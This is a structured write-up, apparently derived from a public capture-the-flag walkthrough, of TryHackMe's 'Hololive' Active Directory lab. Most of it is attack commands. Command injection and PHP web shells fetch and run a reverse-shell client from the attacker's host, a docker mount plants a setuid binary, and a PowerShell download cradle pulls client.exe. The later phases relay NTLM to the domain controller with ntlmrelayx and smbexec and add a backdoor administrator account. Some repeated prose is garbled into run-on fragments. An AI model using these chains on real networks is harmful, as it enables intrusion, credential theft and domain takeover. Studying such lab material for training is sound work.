# Hololive

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1F88C30F78FFFD68`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/hololive.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/hololive.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** TryHackMe
**Difficulty:** 

## Description

You need to log in over web first with the creds you can gain from file inclusion on dev.holo.live to admin.holo.live. Then the below will download the client and run it.

## Concept

You need to log in over web first with the creds you can gain from file inclusion on dev.holo.live to admin.holo.live. Then the below will download the client and run it.

## Objective

Reproduce the documented solution for Hololive and recover the flag.

## Prerequisites

- Ensure smb is not running on PC-FILESRV by running the following from a command prompt: Note after shutdown you will need to re-establish connections, i.e. via rdesktop Kill the service running on port 80 on the attackbox. It can be found with netstat -tulpn. Install some prereqs and get the right version of impacket: Setup a socks proxy to the target machine so ntlm relay will be able to attack t Install: apt install krb5-user cifs-utils; python3 -m pip install .

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- First machine
- Escaping docker
- Privesc
- First windows machine

## Tools

curl, wget, python, file, docker, impacket

## Phases

### analysis: First machine

You need to log in over web first with the creds you can gain from file inclusion on dev.holo.live to admin.holo.live. Then the below will download the client and run it.

```bash
curl -H "Host: admin.holo.live" -H "Cookie: PHPSESSID=r77viip9g6kk79uharpdu94suq" "http://{target_ip}/dashboard.php?cmd=curl+{target_ip}%3a1234/client+>+/tmp/client+%26%26+chmod+%2bx+/tmp/client+%26%26+/tmp/client+{target_ip}%3a3232"
```

### analysis: Escaping docker

The creds for the database are in db_connect.php.

```bash
mysql -u admin -h {target_ip} -p
select '' into outfile '/var/www/html/c.php';
curl "{target_ip}:8080/c.php?1=curl+{target_ip}%3a1234/client+>+/tmp/client+%26%26+chmod+%2bx+/tmp/client+%26%26+/tmp/client+{target_ip}%3a3232"
```

### privilege_escalation: Privesc

Then docker can be exited and the following run to get a root connection: /home/client {target_ip}:3232

```bash
/usr/bin/docker run -v /:/mnt --rm -it ubuntu:18.04 chroot /mnt sh
wget {target_ip}:1234/client -O /home/client && chmod 4555 /home/client
```

### analysis: First windows machine

Reset gurags password to get access to the upload form. This can be done by requesting a reset, then passing the token that the reset responds with in the querystring. Once done, upload a simple-php-shell.php that executes off cmd.

```bash
curl "http://{target_ip}/images/simple-php-shell.php?cmd=powershell+%22%28New-Object+System.Net.WebClient%29.Downloadfile%28%27http%3A%2F%2F10.50.103.246%3A1234%2Fclient.exe%27%2C%27client.exe%27%29%22"
curl "http://{target_ip}/images/simple-php-shell.php?cmd=client.exe+{target_ip}%3A3232"
```

### analysis: Second windows machine, PC-FILESRV01

Set up a socks proxy on the attack box with ssh -ND 9050 -J localhost:3232 . Then install rdesktop and use it with proxychains: proxychains rdesktop {target_ip}. The username is HOLOLIVE/watamet, with the password dumped from the previous machine using mimikatz. Once you have a desktop, open powershell, navigate to c:\windows\tasks, and run:

**Expected:** powershell "(New-Object System.Net.WebClient).Downloadfile('http://{target_ip}:1234/client.exe','client.exe')"
./client.exe {target_ip}:3232

### exploitation: Final attack - ntlm setup

Ensure smb is not running on PC-FILESRV by running the following from a command prompt: Note after shutdown you will need to re-establish connections, i.e. via rdesktop Kill the service running on port 80 on the attackbox. It can be found with netstat -tulpn. Install some prereqs and get the right version of impacket: Setup a socks proxy to the target machine so ntlm relay will be able to attack the DC: Set up a reverse port forward to capture smb packets:

Documented artifact:
sc stop netlogon
sc stop lanmanserver
sc config lanmanserver start= disabled
sc stop lanmanworkstation
sc config lanmanworkstation start= disabled
shutdown -r

### exploitation: Final attack - ntlm setup (command 2)

Ensure smb is not running on PC-FILESRV by running the following from a command prompt: Note after shutdown you will need to re-establish connections, i.e. via rdesktop Kill the service running on port 80 on the attackbox. It can be found with netstat -tulpn. Install some prereqs and get the right version of impacket: Setup a socks proxy to the target machine so ntlm relay will be able to attack the DC: Set up a reverse port forward to capture smb packets:

Documented artifact:
apt install krb5-user cifs-utils
wget https://github.com/SecureAuthCorp/impacket/releases/download/impacket_0_9_22/impacket-0.9.22.tar.gz
tar -xf impacket-0.9.22.tar.gz
cd impacket-0.9.22
python3 -m pip install .

### exploitation: Final attack - ntlm setup (command 3)

Ensure smb is not running on PC-FILESRV by running the following from a command prompt: Note after shutdown you will need to re-establish connections, i.e. via rdesktop Kill the service running on port 80 on the attackbox. It can be found with netstat -tulpn. Install some prereqs and get the right version of impacket: Setup a socks proxy to the target machine so ntlm relay will be able to attack the DC: Set up a reverse port forward to capture smb packets:

```bash
ssh -J {target_ip}:3232 -ND {target_ip}:9050 f9ab0daa2f97e94130d8c74a56ad9e055b3461ae
proxychains ntlmrelayx.py -t smb://{target_ip} -smb2support -socks
```

### analysis: Accesing the DC

Once the ntlm relay establishes a socks proxy (you can check with the command socks) smbexec against this proxy allows rce. First, setup a new socks proxy (possibly using a different machine, as I did): Then use impacket's smbexec to get a very limited shell: Add a new admin user: Then use proxychains and rdesktop to login: proxychains rdesktop {target_ip}. Username will be HOLOLIVE\user1

Documented artifact:
socks4  1080

**Expected:** proxychains smbexec.py HOLOLIVE/SRV-ADMIN@{target_ip} -no-pass
...
net user user1 pass123! /add
net localgroup Administrators /add user1
net localgroup "Remote Desktop Users" /add user1

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/hololive.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/hololive.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
